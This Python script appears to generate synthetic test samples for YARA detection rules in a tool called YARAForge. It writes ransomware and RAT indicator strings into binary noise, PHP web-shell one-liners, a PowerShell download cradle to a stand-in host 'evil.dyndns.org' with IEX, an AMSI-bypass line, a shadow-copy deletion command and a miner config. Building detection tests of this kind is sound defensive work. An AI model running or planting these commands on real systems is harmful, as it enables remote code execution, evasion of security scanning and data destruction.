"""
generate_samples.py — Generates test files that trigger various YARAForge rules.

WARNING: These files are synthetic research artifacts — strings are embedded
in binary noise for rule testing. They are NOT functional malware and cannot
execute any malicious activity. Used purely for validating YARA rule detection.

Generated samples:
  1. fake_ransomware.bin   — Ransomware strings in a binary context
  2. fake_webshell.php     — PHP web shell pattern
  3. fake_powershell.ps1   — Malicious PowerShell download cradle
  4. fake_packed.bin       — UPX-packed binary simulation
  5. fake_cryptominer.json — Mining configuration file
  6. fake_rat.bin          — RAT/backdoor indicator strings
  7. clean_document.txt    — A clean file for negative testing
"""

import argparse
import os
import random
import struct
import sys


def generate_binary_noise(size: int, seed: int = 42) -> bytes:
    """Generate deterministic pseudo-random binary noise."""
    rng = random.Random(seed)
    return bytes([rng.randint(0, 255) for _ in range(size)])


def embed_strings(payload: bytes, strings: list[str]) -> bytes:
    """Embed ASCII strings into a binary payload at random positions."""
    data = bytearray(payload)
    rng = random.Random(99)
    for s in strings:
        encoded = s.encode("ascii")
        if len(data) > len(encoded) + 10:
            pos = rng.randint(0, len(data) - len(encoded) - 5)
            for i, b in enumerate(encoded):
                data[pos + i] = b
    return bytes(data)


def create_fake_ransomware(output_dir: str) -> str:
    """
    Create a synthetic 'ransomware binary' for detection testing.
    Contains ransomware indicator strings embedded in binary noise.
    """
    path = os.path.join(output_dir, "fake_ransomware.bin")

    # MZ header stub (not a real PE, just the magic bytes)
    mz_header = bytes([
        0x4D, 0x5A, 0x90, 0x00, 0x03, 0x00, 0x00, 0x00,  # MZ magic + fields
        0x04, 0x00, 0x00, 0x00, 0xFF, 0xFF, 0x00, 0x00,
    ])

    noise = generate_binary_noise(2048, seed=1)

    ransomware_strings = [
        "README_TO_DECRYPT",
        "YOUR_FILES_ARE_ENCRYPTED",
        "CryptEncrypt",
        "CryptGenKey",
        "CryptAcquireContext",
        "vssadmin delete shadows",
        "HOW_TO_RECOVER",
        ".encrypted",
        "WanaCrypt0r",
    ]

    payload = mz_header + noise
    payload = embed_strings(payload, ransomware_strings)

    with open(path, "wb") as fh:
        fh.write(payload)

    print(f"[+] Created: {path} ({len(payload)} bytes)")
    return path


def create_fake_webshell(output_dir: str) -> str:
    """
    Create a synthetic PHP web shell for detection testing.
    This is a text file with web shell patterns — it is not executable.
    """
    path = os.path.join(output_dir, "fake_webshell.php")

    content = """<?php
/*
 * SYNTHETIC WEB SHELL — FOR YARA RULE TESTING ONLY
 * This file is NOT functional and serves only as a detection test artifact.
 * Created by YARAForge sample generator.
 */

// Pattern 1: China Chopper one-liner style
// @eval($_POST['cmd']);

// Pattern 2: System execution via user input
// system($_GET['exec']);

// Pattern 3: Shell execution
// shell_exec($_REQUEST['run']);

// Pattern 4: Base64 decode execution
// eval(base64_decode($_POST['payload']));

// Pattern 5: passthru function
// passthru($_REQUEST['command']);

// This is a comment — the strings below are embedded for detection testing
$test_indicator_1 = "eval($_POST[";
$test_indicator_2 = "system($_GET[";
$test_indicator_3 = "shell_exec(";
$test_indicator_4 = "$_REQUEST[";
$test_indicator_5 = "passthru(";
$test_header = "<?php";

echo "This is a test file for YARAForge web shell detection rules.";
echo "It contains indicator strings but is NOT a functional web shell.";
?>
"""

    with open(path, "w", encoding="utf-8") as fh:
        fh.write(content)

    print(f"[+] Created: {path} ({len(content)} bytes)")
    return path


def create_fake_powershell(output_dir: str) -> str:
    """
    Create a synthetic malicious PowerShell script for testing.
    """
    path = os.path.join(output_dir, "fake_dropper.ps1")

    content = """# SYNTHETIC POWERSHELL DROPPER — FOR YARA RULE TESTING ONLY
# This script is NOT functional. It contains indicator strings for YARA testing.
# Created by YARAForge sample generator.

# Pattern: Encoded command execution
# powershell.exe -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand SQBFAFgA

# Pattern: Download cradle
# $client = New-Object Net.WebClient
# $client.DownloadString('https://evil.dyndns.org/stage2')|IEX

# Pattern: AMSI bypass reference
# [Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)

# Test indicators (not executed)
$indicators = @(
    "-ExecutionPolicy Bypass",
    "-WindowStyle Hidden",
    "-EncodedCommand",
    "Net.WebClient",
    "DownloadString(",
    "IEX(",
    "amsiInitFailed",
    "AmsiScanBuffer",
    "Invoke-Expression"
)

Write-Host "YARAForge test file: PowerShell dropper indicators present"
Write-Host "File contains $($indicators.Count) test indicators"
"""

    with open(path, "w", encoding="utf-8") as fh:
        fh.write(content)

    print(f"[+] Created: {path} ({len(content)} bytes)")
    return path


def create_fake_packed_binary(output_dir: str) -> str:
    """
    Create a synthetic 'UPX-packed' binary for packer detection testing.
    """
    path = os.path.join(output_dir, "fake_packed.bin")

    # MZ header
    mz = bytes([0x4D, 0x5A, 0x90, 0x00] + [0x00] * 60)

    # UPX section markers
    upx_markers = b"UPX0\x00" + b"\x00" * 3 + b"UPX1\x00" + b"\x00" * 3 + b"UPX!\x00"

    # UPX stub (x86 decompression stub signature)
    upx_stub = bytes([
        0x60, 0xBE, 0x00, 0x10, 0x40, 0x00, 0x8D, 0xBE,
        0x00, 0xF0, 0xFF, 0xFF, 0x57, 0xEB, 0x0B, 0x90,
    ])

    # Version string
    upx_version = b"$Info: This file is packed with the UPX executable packer http://upx.sourceforge.net $\n"

    noise = generate_binary_noise(1024, seed=3)

    payload = mz + upx_markers + upx_stub + upx_version + noise

    with open(path, "wb") as fh:
        fh.write(payload)

    print(f"[+] Created: {path} ({len(payload)} bytes)")
    return path


def create_fake_cryptominer_config(output_dir: str) -> str:
    """
    Create a synthetic XMRig mining configuration file.
    """
    path = os.path.join(output_dir, "fake_miner_config.json")

    content = """{
    "YARAFORGE_TEST_FILE": "synthetic miner config - not functional",
    "url": "stratum+tcp://pool.minexmr.com:4444",
    "user": "4BGGo3R1dNFhVS3wEqwwkaPyZ5AdmncvAG6GcDEGL2K16Vd51n6ja8XZnJeYFBuD9XWnFWqZpL3M9sMDDhE1bqFB7NJKH",
    "pass": "x",
    "donate-level": 0,
    "cpu-priority": 5,
    "max-cpu-usage": 95,
    "algo": "rx/0",
    "pools": [
        {
            "url": "stratum+ssl://supportxmr.com:443",
            "user": "4BGGo3R1dNFhVS3wEqwwkaPyZ5AdmncvAG6GcDEGL2K16Vd51n6ja8XZnJeYFBuD9XWnFWqZpL3M9sMDDhE1bqFB7NJKH",
            "pass": "miner1"
        }
    ]
}
"""

    with open(path, "w", encoding="utf-8") as fh:
        fh.write(content)

    print(f"[+] Created: {path} ({len(content)} bytes)")
    return path


def create_fake_rat_binary(output_dir: str) -> str:
    """
    Create a synthetic RAT indicator binary for detection testing.
    """
    path = os.path.join(output_dir, "fake_rat.bin")

    mz_header = bytes([0x4D, 0x5A, 0x90, 0x00] + [0x00] * 60)
    noise1 = generate_binary_noise(512, seed=5)

    rat_strings = [
        "SetWindowsHookEx",
        "GetAsyncKeyState",
        "BitBlt",
        "GetDesktopWindow",
        "WSAStartup",
        "CreateToolhelp32Snapshot",
        "CreateProcess",
        "cmd.exe",
        "VirtualAllocEx",
        "WriteProcessMemory",
        "CreateRemoteThread",
    ]

    noise2 = generate_binary_noise(512, seed=6)
    payload = mz_header + noise1 + noise2
    payload = embed_strings(payload, rat_strings)

    with open(path, "wb") as fh:
        fh.write(payload)

    print(f"[+] Created: {path} ({len(payload)} bytes)")
    return path


def create_clean_file(output_dir: str) -> str:
    """
    Create a clean file that should NOT trigger any YARA rules.
    Used for false positive testing.
    """
    path = os.path.join(output_dir, "clean_document.txt")

    content = """YARAForge Clean File — False Positive Test
==========================================

This file is designed to NOT trigger any YARA detection rules.
It contains only normal text content with no suspicious patterns.

About YARA:
YARA is a tool aimed at helping malware researchers identify and
classify malware samples. It allows the creation of descriptions
of malware families based on textual or binary patterns.

This document discusses the history of YARA and its use in
cybersecurity investigations. YARA rules are used by virtually
every incident response team and malware analysis laboratory
in the world.

Normal business content:
- Meeting schedule for Q2 2026
- Project milestones and deliverables
- Team communication guidelines
- Security awareness training dates

If this file triggers any detection rules, those rules have
false positive issues that need to be reviewed.

Created by: YARAForge Sample Generator
Purpose: Negative test case for YARA rule validation
"""

    with open(path, "w", encoding="utf-8") as fh:
        fh.write(content)

    print(f"[+] Created: {path} ({len(content)} bytes)")
    return path


def main():
    parser = argparse.ArgumentParser(
        description="Generate YARAForge test sample files"
    )
    parser.add_argument(
        "--output", "-o",
        default=os.path.join(os.path.dirname(__file__), "generated"),
        help="Output directory for generated samples",
    )
    args = parser.parse_args()

    os.makedirs(args.output, exist_ok=True)

    print(f"[*] Generating test samples in: {args.output}")
    print("-" * 50)

    create_fake_ransomware(args.output)
    create_fake_webshell(args.output)
    create_fake_powershell(args.output)
    create_fake_packed_binary(args.output)
    create_fake_cryptominer_config(args.output)
    create_fake_rat_binary(args.output)
    create_clean_file(args.output)

    print("-" * 50)
    print(f"[+] All samples generated in: {args.output}")
    print()
    print("To scan these samples:")
    print(f"  python -m yaraforge scan --target {args.output} --recursive")


if __name__ == "__main__":
    main()
